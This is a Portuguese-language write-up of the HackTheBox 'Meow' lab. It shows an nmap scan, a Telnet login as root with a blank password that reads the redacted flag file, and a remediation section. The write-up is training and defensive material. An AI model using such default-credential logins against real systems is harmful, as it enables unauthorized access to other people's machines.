# HackTheBox — Meow (Starting Point)

**Dificuldade:** Very Easy · **OS:** Linux · **Categoria:** telnet · default/blank-creds

## Recon

```
$ nmap -sV <target>
PORT   STATE SERVICE VERSION
23/tcp open  telnet  Linux telnetd
```

Só a **porta 23 (Telnet)** aberta — protocolo em texto puro, sem criptografia.

## Exploração

Telnet com usuário **root** e **senha em branco** (credencial padrão/ausente):

```
$ telnet <target>
Meow login: root
   (sem senha)
root@Meow:~# cat /root/flag.txt
<flag: 32 hex chars — redigida>
```

Como o Windows não traz cliente telnet, automatizei o login por socket cru tratando a
negociação IAC do Telnet — ver [`meow.py`](meow.py):

```
$ python meow.py <target>
>>> FLAG MEOW: ********************************
```

## Correção (defesa)

- **Nunca** expor **Telnet** (porta 23): é texto puro; use **SSH**.
- **Nunca** deixar `root` com senha em branco ou padrão.
- Firewall nas portas de administração; princípio do menor privilégio.

O problema não foi um exploit sofisticado — foi **configuração**: serviço inseguro exposto
com credencial ausente. É o tipo de erro que varredura automatizada acha em segundos.
